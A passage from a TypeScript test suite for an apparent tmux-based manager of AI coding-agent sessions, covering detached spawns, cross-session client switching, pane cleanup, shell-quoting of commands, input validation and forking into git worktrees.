      expect(res.status).toBeGreaterThanOrEqual(500);
      expect(argv.map((a) => a[1])).toEqual([
        "new-window",
        "send-keys",
        "kill-pane",
      ]);
      expect(argv[2]).toEqual(["tmux", "kill-pane", "-t", "%99"]);
    } finally {
      restore();
    }
  });

  it("detaching passes -d and skips select-window", async () => {
    // Both halves are needed. `-d` stops tmux making the new window
    // current (which it does by default), and skipping select-window
    // stops us switching back to it afterwards. Either one alone leaves
    // `--detach` yanking the caller's view.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: true }),
      );
      expect(argv[0]).toContain("-d");
      expect(argv.map((a) => a[1])).not.toContain("select-window");
    } finally {
      restore();
    }
  });

  it("not detaching omits -d and still selects the new window", async () => {
    // The default. A regression here would stop every plain spawn from
    // focusing what it just created.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: false }),
      );
      expect(argv[0]).not.toContain("-d");
      expect(argv.map((a) => a[1])).toContain("select-window");
    } finally {
      restore();
    }
  });

  it("omitted detach behaves like false", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      await internals.handleRequest(spawnRequest({ agent: "prompty", cwd }));
      expect(argv[0]).not.toContain("-d");
      expect(argv.map((a) => a[1])).toContain("select-window");
    } finally {
      restore();
    }
  });

  it("treats an explicitly null detach as absent", async () => {
    // The rest of the spawn body (prompt, resume, fork) deliberately reads an
    // explicit null as "field omitted", for clients that serialize it that
    // way; detach 400ing on it was the odd one out.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: null }),
      );

      expect(res.status).toBe(200);
      expect(argv[0]).not.toContain("-d");
      expect(argv.map((a) => a[1])).toContain("select-window");
    } finally {
      restore();
    }
  });

  it("rejects a truthy non-boolean detach instead of treating it as true", async () => {
    // Before the fix, `body` was an unchecked cast: the string "false" is
    // truthy, so it passed tmux `-d` and suppressed `select-window` — the
    // opposite of what the caller wrote.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: "false" }),
      );
      expect(res.status).toBe(400);
      expect(((await res.json()) as { error: string }).error).toContain(
        "detach",
      );
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  describe("cross-session target (#75)", () => {
    // `--target` accepts any pane on the server, so it can name one in a
    // DIFFERENT session than the caller. `select-window` cannot move an
    // attached client between sessions — it only changes which window is
    // current inside the target's session — so the spawn used to report
    // success and leave the user where they were. Verified by hand on an
    // isolated tmux server: a client attached to A stayed on A across
    // `select-window -t <pane in B>` and followed `switch-client -c <tty>`.
    const twoSessions = { "%1": "@1 $1", "%2": "@2 $2" };
    /** The caller (session `$1`) has a terminal of its own attached. */
    const callerAttached = { $1: ["/dev/ttys004"] };

    /** The tmux argv that was supposed to move the caller's view. */
    function focusCall(argv: string[][]): string[] | undefined {
      return argv.find(
        (a) => a[1] === "select-window" || a[1] === "switch-client",
      );
    }

    it("switches the caller's client to a target in another session", async () => {
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder(
        {},
        twoSessions,
        callerAttached,
      );
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
            callerTty: "/dev/ttys004",
          }),
        );

        expect(res.status).toBe(200);
        expect(focusCall(argv)).toEqual([
          "tmux",
          "switch-client",
          "-c",
          "/dev/ttys004",
          "-t",
          "%99",
        ]);
      } finally {
        restore();
      }
    });

    it("still just selects the window when the target is in the caller's session", async () => {
      // Byte-for-byte the pre-fix behavior, which is the whole safety
      // property: a spawn in your own session must not touch your client.
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder(
        {},
        { "%1": "@1 $1", "%2": "@2 $1" },
      );
      try {
        await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
            callerTty: "/dev/ttys004",
          }),
        );

        expect(focusCall(argv)).toEqual(["tmux", "select-window", "-t", "%99"]);
        expect(argv.map((a) => a[1])).not.toContain("switch-client");
        // Nothing to verify, so nothing is asked.
        expect(argv.map((a) => a[1])).not.toContain("list-clients");
      } finally {
        restore();
      }
    });

    it("refuses to move a client that is not in the caller's session", async () => {
      // The bystander case, and the reason the tty alone is not enough:
      // spawning from a DETACHED session makes tmux's `#{client_tty}` fall
      // back to the most-recently-active client of ANY session, so the CLI
      // honestly reports a terminal that belongs to someone else's work.
      // Switching it would drag that user into a pane they never asked for —
      // strictly worse than the `select-window` this replaced.
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder({}, twoSessions, {
        // The caller's session `$1` has nobody attached; the tty the CLI sent
        // is a client of some third session entirely.
        $1: [],
      });
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
            callerTty: "/dev/ttys004",
          }),
        );

        expect(res.status).toBe(200);
        expect(focusCall(argv)).toEqual(["tmux", "select-window", "-t", "%99"]);
        expect(argv.map((a) => a[1])).not.toContain("switch-client");
        // Membership is asked about the CALLER's session, not the target's.
        expect(argv.find((a) => a[1] === "list-clients")).toEqual([
          "tmux",
          "list-clients",
          "-t",
          "$1",
          "-F",
          "#{client_tty}",
        ]);
      } finally {
        restore();
      }
    });

    it("refuses when the membership probe itself fails", async () => {
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder(
        { "list-clients": { code: 1, out: "" } },
        twoSessions,
      );
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
            callerTty: "/dev/ttys004",
          }),
        );

        expect(res.status).toBe(200);
        expect(focusCall(argv)).toEqual(["tmux", "select-window", "-t", "%99"]);
      } finally {
        restore();
      }
    });

    it("suppresses the switch entirely when detached", async () => {
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder({}, twoSessions);
      try {
        await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
            callerTty: "/dev/ttys004",
            detach: true,
          }),
        );

        expect(focusCall(argv)).toBeUndefined();
        // And the caller's pane is not even probed: nothing downstream of
        // `--detach` can use the answer.
        expect(argv.filter((a) => a[1] === "display-message")).toHaveLength(1);
      } finally {
        restore();
      }
    });

    it("selects the window when no client tty was sent", async () => {
      // Older CLIs, and every caller that places by `callerPane` alone. The
      // daemon has no client of its own, so with nothing to name it falls
      // back rather than moving whichever client tmux would have picked.
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder({}, twoSessions);
      try {
        await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
          }),
        );

        expect(focusCall(argv)).toEqual(["tmux", "select-window", "-t", "%99"]);
        // The second probe is skipped too, so a spawn with no tty costs
        // exactly the tmux round-trips it always did.
        expect(argv.filter((a) => a[1] === "display-message")).toHaveLength(1);
      } finally {
        restore();
      }
    });

    it("logs a focus command tmux refused instead of dropping it", async () => {
      // The response still says `success: true`, and honestly so — the pane
      // exists and the agent is running. But a switch that silently did
      // nothing would leave the user with a view that never moved and no
      // trace anywhere of why. `can't find client` is the live failure mode
      // now that the tty arrives from off-process.
      const errors: string[] = [];
      const errorSpy = spyOn(console, "error").mockImplementation(
        (...args: unknown[]) => {
          errors.push(args.join(" "));
        },
      );
      const { internals } = serverForAgents([promptAgent]);
      const { restore } = withTmuxRecorder(
        { "switch-client": { code: 1, out: "", err: "can't find client\n" } },
        twoSessions,
        callerAttached,
      );
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerPane: "%1",
            callerTty: "/dev/ttys004",
          }),
        );

        expect(res.status).toBe(200);
        const logged = errors.join("\n");
        expect(logged).toContain("switch-client");
        expect(logged).toContain("%99");
        expect(logged).toContain("can't find client");
      } finally {
        errorSpy.mockRestore();
        restore();
      }
    });

    it("rejects a callerTty that is not a device path", async () => {
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder({}, twoSessions);
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            agent: "prompty",
            cwd,
            target: "%2",
            callerTty: "not-a-tty",
          }),
        );

        expect(res.status).toBe(400);
        expect(((await res.json()) as { error: string }).error).toContain(
          "callerTty",
        );
        expect(argv).toHaveLength(0);
      } finally {
        restore();
      }
    });
  });

  it("succeeds without killing the pane when select-window itself throws", async () => {
    // The agent is already running by the time select-window runs
    // (send-keys succeeded), so a focus-switch failure here must not be
    // reported as a failed spawn or tear down a session the caller can
    // already see.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder({
      "select-window": { throws: true },
    });
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: false }),
      );
      expect(res.status).toBe(200);
      expect(argv.map((a) => a[1])).not.toContain("kill-pane");
    } finally {
      restore();
    }
  });

  it("kills the new pane when the command cannot be sent", async () => {
    // The pane exists by then, so a failure that leaves it behind strands
    // an empty shell the caller never asked for.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder({
      "send-keys": { code: 1, out: "" },
    });
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: true }),
      );
      expect(res.status).toBe(500);
      expect(argv.map((a) => a[1])).toEqual([
        "new-window",
        "send-keys",
        "kill-pane",
      ]);
      expect(argv[2]).toEqual(["tmux", "kill-pane", "-t", "%99"]);
    } finally {
      restore();
    }
  });

  it("rejects an unknown split direction and a non-pane target", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const bad = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, split: "horizontal" }),
      );
      expect(bad.status).toBe(400);
      const badTarget = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, target: "@3" }),
      );
      expect(badTarget.status).toBe(400);
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("types the agent's promptCommand into the pane", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          prompt: "don't stop",
          detach: true,
        }),
      );
      expect(res.status).toBe(200);
      expect(argv[1]).toEqual([
        "tmux",
        "send-keys",
        "-t",
        "%99",
        "prompty 'don'\\''t stop'",
        "Enter",
      ]);
    } finally {
      restore();
    }
  });

  it("threads --model through to the composed agent command", async () => {
    // `normalizeModel` and the builders are each unit-tested, but nothing
    // proved the wire field travels between them: dropping `model` from the
    // `buildAgentSpawnCommand` call left every other test green.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          prompt: "go",
          model: "opus",
          detach: true,
        }),
      );
      expect(res.status).toBe(200);
      expect(argv[1]).toEqual([
        "tmux",
        "send-keys",
        "-t",
        "%99",
        "prompty --model opus 'go'",
        "Enter",
      ]);
    } finally {
      restore();
    }
  });

  it("refuses a flag-shaped model with nothing created", async () => {
    // The value is spliced unquoted, so the refusal has to land before the
    // pane exists rather than after it.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, model: "-x", detach: true }),
      );
      expect(res.status).toBe(400);
      const { error } = (await res.json()) as { error: string };
      expect(error).toContain("Invalid 'model' field");
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("refuses a prompt spawn for an agent with no promptCommand", async () => {
    // The old code emitted `--prompt` for every agent, which silently
    // means one-shot print mode (Copilot) or an unknown flag (pi).
    const { internals } = serverForAgents([noPromptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "flagless", cwd, prompt: "hi" }),
      );
      expect(res.status).toBe(400);
      expect(((await res.json()) as { error: string }).error).toContain(
        "promptCommand",
      );
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  describe("forking a session", () => {
    const forkAgent: AgentDef = {
      ...promptAgent,
      name: "forky",
      executable: "forky",
      forkCommand: "{bin} --resume {id} --fork-session",
    };
    const noForkAgent: AgentDef = {
      ...forkAgent,
      name: "unforkable",
      executable: "unforkable",
      forkCommand: undefined,
    };
    /** The shape Claude ships: resume by transcript PATH, so the fork is not
     *  tied to the directory the source happens to be sitting in. */
    const pathForkAgent: AgentDef = {
      ...forkAgent,
      name: "pathy",
      executable: "pathy",
      forkCommand: "{bin} --resume '{path}' --fork-session",
    };

    /**
     * tmux stubbed, everything else left alone, for the cases that drive REAL
     * git: a destination guard resolving two checkouts, or a worktree the
     * request actually creates. `withTmuxRecorder` intercepts every spawn, so
     * it cannot be used for those.
     */
    function withTmuxOnly() {
      const original = Bun.spawn;
      const argv: string[][] = [];
      Bun.spawn = ((spawned: string[], opts?: unknown) => {
        if (spawned[0] !== "tmux") {
          return (original as (a: string[], b?: unknown) => unknown)(
            spawned,
            opts,
          );
        }
        argv.push(spawned);
        const out = spawned[1] === "display-message" ? "@9 $3\n" : "%99\n";
        return {
          exited: Promise.resolve(0),
          stdout: new Blob([out]).stream(),
          stderr: new Blob([""]).stream(),
        };
      }) as unknown as typeof Bun.spawn;
      return { argv, restore: () => (Bun.spawn = original) };
    }

    const fixtureEnv = {
      ...process.env,
      GIT_AUTHOR_NAME: "t",
      GIT_AUTHOR_EMAIL: "t@t",
      GIT_COMMITTER_NAME: "t",
      GIT_COMMITTER_EMAIL: "t@t",
    };
    function fixtureGit(cwd: string, ...args: string[]): void {
      const proc = Bun.spawnSync(["git", "-C", cwd, ...args], {
        env: fixtureEnv,
        stdout: "pipe",
        stderr: "pipe",
      });
      if (proc.exitCode !== 0) {
        throw new Error(
          `git ${args.join(" ")} failed: ${proc.stderr.toString()}`,
        );
      }
    }
    /** git's trimmed stdout, for the assertions that read a fixture back. */
    function gitOut(cwd: string, args: string[]): string {
      return Bun.spawnSync(["git", "-C", cwd, ...args], {
        env: fixtureEnv,
        stdout: "pipe",
        stderr: "pipe",
      })
        .stdout.toString()
        .trim();
    }
    /** Whatever `git init` named it here; `init.defaultBranch` is the user's. */
    function defaultBranch(repo: string): string {
      return gitOut(repo, ["rev-parse", "--abbrev-ref", "HEAD"]);
    }
    /** A one-commit repo, realpath'd so it compares equal to git's answer. */
    function fixtureRepo(): string {
      const repo = realpathSync(mkdtempSync(join(tmpdir(), "ccmux-forkid-")));
      Bun.spawnSync(["git", "init", "-q", repo], { env: fixtureEnv });
      fixtureGit(repo, "commit", "-q", "--allow-empty", "-m", "x");
      return repo;
    }

    /** A readable transcript on disk, since a `{path}` fork stats the file. */
    function transcriptFor(
      manager: SessionManager,
      sessionId: string,
      name = "src-sid.jsonl",
    ): { path: string; cleanup: () => void } {
      const dir = mkdtempSync(join(tmpdir(), "ccmux-forkpath-"));
      const path = join(dir, name);
      writeFileSync(path, "{}\n");
      manager.setLogPath(sessionId, path);
      return {
        path,
        cleanup: () => rmSync(dir, { recursive: true, force: true }),
      };
    }

    /** A row of `agentType` sitting in a pane in a real cwd. `null` for the
     *  native id is the no-hooks case: an agent ccmux can see but whose
     *  conversation it cannot name. */
    function trackedSession(
      manager: SessionManager,
      agentType: string,
      nativeSessionId: string | null = "src-sid",
    ) {
      return manager.createPaneTrackedSession({
        agentType,
        paneId: "%3",
        cwd,
        pid: 4242,
        nativeSessionId: nativeSessionId ?? undefined,
      });
    }

    it("builds the fork command from the source session's native id", async () => {
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[0]?.[1]).toBe("new-window");
        expect(argv[1]).toEqual([
          "tmux",
          "send-keys",
          "-t",
          "%99",
          "forky --resume src-sid --fork-session",
          "Enter",
        ]);
      } finally {
        restore();
      }
    });

    it("carries --model into the fork command", async () => {
      // Same wire-threading gap as the spawn path, on the other builder:
      // `forkAgent` uses the id form, so this also pins that branch.
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, model: "opus", detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]).toEqual([
          "tmux",
          "send-keys",
          "-t",
          "%99",
          "forky --model opus --resume src-sid --fork-session",
          "Enter",
        ]);
      } finally {
        restore();
      }
    });

    it("takes the agent from the source, ignoring the caller's", async () => {
      const { manager, internals } = serverForAgents([forkAgent, noForkAgent]);
      const source = trackedSession(manager, "forky");
      const { argv, restore } = withTmuxRecorder();
      try {
        // `agent` names a DIFFERENT agent and is ignored: the conversation
        // being continued decides what runs, not the caller.
        const res = await internals.handleRequest(
          spawnRequest({
            fork: source.id,
            agent: "unforkable",
            detach: true,
          }),
        );
        expect(res.status).toBe(200);
        // And with no cwd sent it starts in the SOURCE's directory.
        expect(argv[0]).toContain(source.cwd);
        expect(argv[1]?.[4]).toContain("forky --resume src-sid");
      } finally {
        restore();
      }
    });

    it("resolves the source by native id as well as by tracked id", async () => {
      const { manager, internals } = serverForAgents([forkAgent]);
      trackedSession(manager, "forky", "native-abc");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: "native-abc", detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]?.[4]).toBe("forky --resume native-abc --fork-session");
      } finally {
        restore();
      }
    });

    it("places the fork where the caller asks, beside the source pane", async () => {
      // Placement stays entirely the caller's: the fork path adds no
      // targeting of its own, which is what keeps command construction and
      // pane placement independent.
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({
            fork: source.id,
            split: "h",
            target: "%3",
            detach: true,
          }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]?.slice(1, 6)).toEqual([
          "split-window",
          "-h",
          "-d",
          "-t",
          "%3",
        ]);
      } finally {
        restore();
      }
    });

    it("refuses an agent with no forkCommand", async () => {
      const { manager, internals } = serverForAgents([noForkAgent]);
      const source = trackedSession(manager, "unforkable");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id }),
        );
        expect(res.status).toBe(400);
        expect(((await res.json()) as { error: string }).error).toContain(
          "forkCommand",
        );
        expect(argv).toHaveLength(0);
      } finally {
        restore();
      }
    });

    it("refuses a row with no native session id", async () => {
      // Pane-tracked without hooks: ccmux knows an agent is running there
      // but not which conversation, so there is nothing to continue.
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky", null);
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id }),
        );
        expect(res.status).toBe(400);
        expect(((await res.json()) as { error: string }).error).toContain(
          "no native session id",
        );
        expect(argv).toHaveLength(0);
      } finally {
        restore();
      }
    });

    it("forks into a DIFFERENT directory", async () => {
      // This used to be a 400. The model behind it was wrong: `--resume <id>`
      // is repo-scoped (it also tries every checkout `git worktree list`
      // reports), and the built-in template now resumes by transcript path,
      // which is directory-independent outright. The equality test refused
      // destinations that work, and never fired on the path the picker uses.
      const { manager, internals } = serverForAgents([pathForkAgent]);
      const source = trackedSession(manager, "pathy");
      const { path, cleanup } = transcriptFor(manager, source.id);
      const elsewhere = realpathSync(
        mkdtempSync(join(tmpdir(), "ccmux-fork-")),
      );
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, cwd: elsewhere, detach: true }),
        );
        expect(res.status).toBe(200);
        // The pane really is created in the requested directory, and the
        // command it runs points at the source's own transcript.
        expect(argv[0]).toContain(elsewhere);
        expect(argv[1]?.[4]).toBe(`pathy --resume '${path}' --fork-session`);
      } finally {
        restore();
        cleanup();
        rmSync(elsewhere, { recursive: true, force: true });
      }
    });

    it("defaults to the source's directory when no cwd is sent", async () => {
      // What the picker does, and the reason it is a default rather than a
      // constraint: a fork belongs beside its original.
      const { manager, internals } = serverForAgents([pathForkAgent]);
      const source = trackedSession(manager, "pathy");
      const { cleanup } = transcriptFor(manager, source.id);
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[0]).toContain(source.cwd);
      } finally {
        restore();
        cleanup();
      }
    });

    it("quotes a transcript path containing a space and a quote", async () => {
      // Byte-exact, because this string is typed into a pane's shell and a
      // project directory can legally hold either character.
      const { manager, internals } = serverForAgents([pathForkAgent]);
      const source = trackedSession(manager, "pathy");
      const { path, cleanup } = transcriptFor(
        manager,
        source.id,
        "it's a.jsonl",
      );
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]?.[4]).toBe(
          `pathy --resume '${path.replace(/'/g, "'\\''")}' --fork-session`,
        );
        // Spelled out once, so a change to the escaping cannot pass by
        // rewriting the expression above.
        expect(argv[1]?.[4]).toContain("/it'\\''s a.jsonl'");
      } finally {
        restore();
        cleanup();
      }
    });

    it("refuses a {path} fork with no usable transcript, creating no pane", async () => {
      // The path form's whole value is that the agent opens the file instead
      // of deriving a directory. A path that resolves to nothing reproduces
      // the failure it prevents: a live pane that found no conversation,
      // which ccmux cannot detect. So this has to 400 BEFORE tmux is touched.
      const dir = mkdtempSync(join(tmpdir(), "ccmux-forkpath-"));
      const unusable = [
        // Never recorded (no hooks yet, or a row that has not taken a turn).
        null,
        // Relative, so it would resolve against the destination's cwd.
        "relative/src-sid.jsonl",
        // Absolute and named right, but not on disk.
        join(dir, "gone.jsonl"),
      ];
      try {
        for (const logPath of unusable) {
          const { manager, internals } = serverForAgents([pathForkAgent]);
          const source = trackedSession(manager, "pathy");
          if (logPath !== null) manager.setLogPath(source.id, logPath);
          const { argv, restore } = withTmuxRecorder();
          try {
            const res = await internals.handleRequest(
              spawnRequest({ fork: source.id, detach: true }),
            );
            expect(res.status).toBe(400);
            const { error } = (await res.json()) as { error: string };
            expect(error).toContain("Cannot fork session src-sid");
            // Actionable: names both ways out.
            expect(error).toContain("ccmux setup");
            expect(error).toContain("--resume {id}");
            expect(argv).toHaveLength(0);
          } finally {
            restore();
          }
        }
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    });

    it("still forks an id-based template with no transcript at all", async () => {
      // The compatibility fallback. `--resume <absolute path>` is
      // undocumented (verified on Claude Code 2.1.218 through 2.1.220), so
      // reverting `agents.<name>.forkCommand` to the id form in ccmux.json
      // has to keep working, transcript or no transcript.
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      expect(source.logPath).toBeNull();
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]?.[4]).toBe("forky --resume src-sid --fork-session");
      } finally {
        restore();
      }
    });

    it("allows an explicit cwd that MATCHES the source", async () => {
      // Echoing the session's own cwd is as accepted as omitting it.
      const { manager, internals } = serverForAgents([forkAgent]);
      const source = trackedSession(manager, "forky");
      const { argv, restore } = withTmuxRecorder();
      try {
        const res = await internals.handleRequest(
          spawnRequest({ fork: source.id, cwd: source.cwd, detach: true }),
        );
        expect(res.status).toBe(200);
        expect(argv[1]?.[4]).toContain("forky --resume src-sid");
      } finally {
        restore();
      }
    });

    /**
     * The id-form template is repo-scoped, so its destination is not free the
     * way a `{path}` fork's is. These two drive real git (the guard resolves
     * both directories' main checkout), so tmux is stubbed on its own.
     */
    describe("an id-form template's destination", () => {
      it("is refused outside the source's repository, creating no pane", async () => {
        // `claude --resume <id>` derives the project directory from the launch
        // cwd and falls back to every checkout `git worktree list` reports, so
        // from outside the repo it finds no conversation, prints "No
        // conversation found" and drops to a shell: a live pane ccmux cannot
        // tell from a working fork. Refused before tmux is touched.
        const repo = fixtureRepo();
        const elsewhere = realpathSync(
          mkdtempSync(join(tmpdir(), "ccmux-forkid-out-")),
        );
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = manager.createPaneTrackedSession({
          agentType: "forky",
          paneId: "%3",
          cwd: repo,
          pid: 4242,
          nativeSessionId: "src-sid",
        });
        const { argv, restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, cwd: elsewhere, detach: true }),
          );

          expect(res.status).toBe(400);
          const { error } = (await res.json()) as { error: string };
          // Names the cause and the way out, since the id form is itself the
          // escape hatch someone chose in ccmux.json.
          expect(error).toContain("forkCommand");
          expect(error).toContain("{path}");
          expect(argv).toHaveLength(0);
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
          rmSync(elsewhere, { recursive: true, force: true });
        }
      });

      it("accepts a sibling worktree of the same repository", async () => {
        // The guard is repo-scoped, not the plain cwd equality it replaces:
        // every checkout of the repo is a directory the id resolves from, and
        // forking into one is the whole point of the worktree destination.
        const repo = fixtureRepo();
        const sibling = join(repo, "trees", "feature");
        fixtureGit(repo, "worktree", "add", "-q", "-b", "feature", sibling);
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = manager.createPaneTrackedSession({
          agentType: "forky",
          paneId: "%3",
          cwd: repo,
          pid: 4242,
          nativeSessionId: "src-sid",
        });
        const { argv, restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, cwd: sibling, detach: true }),
          );

          expect(res.status).toBe(200);
          expect(argv[0]).toContain(sibling);
          expect(argv[1]?.[4]).toBe("forky --resume src-sid --fork-session");
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });
    });

    /**
     * A fork whose destination the request CREATES (issue #70). Real git
     * throughout: the worktree, its branch and the ref it was cut from are
     * the whole subject, so stubbing git would test nothing.
     */
    describe("into a new worktree", () => {
      /** The source of a fork: a live agent sitting in `repo`. */
      function sourceIn(manager: SessionManager, repo: string) {
        return manager.createPaneTrackedSession({
          agentType: "forky",
          paneId: "%3",
          cwd: repo,
          pid: 4242,
          nativeSessionId: "src-sid",
        });
      }

      it("creates the worktree and starts the fork inside it", async () => {
        const repo = fixtureRepo();
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { argv, restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({
              fork: source.id,
              worktree: { name: "forked" },
              detach: true,
            }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { name: string; path: string; created: boolean };
          };
          const path = join(repo, ".claude", "worktrees", "forked");
          expect(body.worktree).toMatchObject({
            name: "forked",
            path,
            created: true,
          });
          expect(existsSync(join(path, ".git"))).toBe(true);
          // The worktree is created BEFORE the pane, and the pane opens in
          // it: the destination is the point of the request, so a fork that
          // came up in the source's directory would be a silent no-op.
          expect(argv[0]).toContain(path);
          expect(argv[1]?.[4]).toBe("forky --resume src-sid --fork-session");
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // A fork carries no prompt (`resolveForkSource` refuses one), so the
      // source's branch is the only thing left to name the destination after.
      it("derives the name from the source's branch", async () => {
        const repo = fixtureRepo();
        fixtureGit(repo, "checkout", "-q", "-b", "feat/fork-worktree");
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { name: string; branch: string; base?: string };
          };
          // Slash-bearing branches slugify like any other name.
          expect(body.worktree.name).toBe("feat-fork-worktree-fork");
          expect(body.worktree.branch).toBe("feat-fork-worktree-fork");
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // The name is derived in two places — here and in the dialog's preview
      // — and the cap is where they used to disagree: appending `-fork` past
      // the 40-character cap left `resolveWorktreeName` to trim it back off,
      // so a branch this long forked into a worktree called after ITSELF,
      // which numbering then made `<branch>-2`.
      it("keeps the -fork suffix on a long branch", async () => {
        const repo = fixtureRepo();
        const branch = "long-branch-name-that-runs-right-past-cap";
        expect(branch.length).toBeGreaterThan(39);
        fixtureGit(repo, "checkout", "-q", "-b", branch);
        const { manager, internals } = serverForAgents([forkAgent]);
        const source = sourceIn(manager, repo);
        const { restore } = withTmuxOnly();
        try {
          const res = await internals.handleRequest(
            spawnRequest({ fork: source.id, worktree: {}, detach: true }),
          );

          expect(res.status).toBe(200);
          const body = (await res.json()) as {
            worktree: { name: string; branch: string };
          };
          expect(body.worktree.name.endsWith("-fork")).toBe(true);
          expect(body.worktree.name).not.toBe(branch);
          expect(body.worktree.branch).toBe(body.worktree.name);
        } finally {
          restore();
          rmSync(repo, { recursive: true, force: true });
        }
      });

      // Derived, so a second fork of one branch gets its own checkout rather
      // than joining the first fork's.
